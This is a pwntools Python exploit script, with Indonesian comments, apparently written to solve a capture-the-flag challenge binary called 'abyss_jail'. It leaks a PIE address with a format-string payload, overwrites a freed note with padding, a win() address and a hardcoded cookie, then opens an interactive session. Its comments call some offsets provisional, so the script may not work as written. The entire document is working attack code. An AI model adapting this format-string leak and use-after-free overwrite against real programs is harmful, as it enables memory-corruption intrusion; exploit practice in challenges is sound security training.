from pwn import *

exe = './abyss_jail'
elf = context.binary = ELF(exe, checksec=False)
context.terminal = ['tmux', 'splitw', '-h'] # Sesuaikan jika kamu pakai terminator/gnome-terminal

# KITA GUNAKAN GDB.DEBUG AGAR BISA MELIHAT CRASH SECARA LANGSUNG
io = gdb.debug(exe, gdbscript='''
continue
''')

# =========================================================
log.info("Step 1: Leaking PIE...")
io.sendlineafter(b"nickname:\n", b".".join([b"%p"] * 20))
io.recvuntil(b"hello,\n")
leak_data = io.recvline().decode().strip().split('.')

leaked_addr = 0
for val in leak_data:
    if val.endswith('040'):
        leaked_addr = int(val, 16)
        break

# Asumsi sementara, biarkan saja 0x2040 dan +0
pie_base = leaked_addr - 0x40
win_func = pie_base + 0x1970 

log.success(f"PIE Leak   : {hex(leaked_addr)}")
log.success(f"Win Target : {hex(win_func)}")

# =========================================================
log.info("Step 2: Triggering Overflow...")
def add_note(idx, content):
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"content:", content)

def delete_note(idx):
    io.sendlineafter(b"> ", b"3")
    io.sendlineafter(b"index:", str(idx).encode())

def edit_note(idx, content):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"new content:", content)

add_note(0, b"nakamura")
delete_note(0)

cookie = 0x1337c0defeedbabe
payload = b"A" * 64
payload += p64(win_func)
payload += p64(cookie)

edit_note(0, payload)

# =========================================================
log.info("Step 3: Executing win()...")
io.sendlineafter(b"> ", b"4")
io.sendlineafter(b"index:", b"0")

io.interactive()
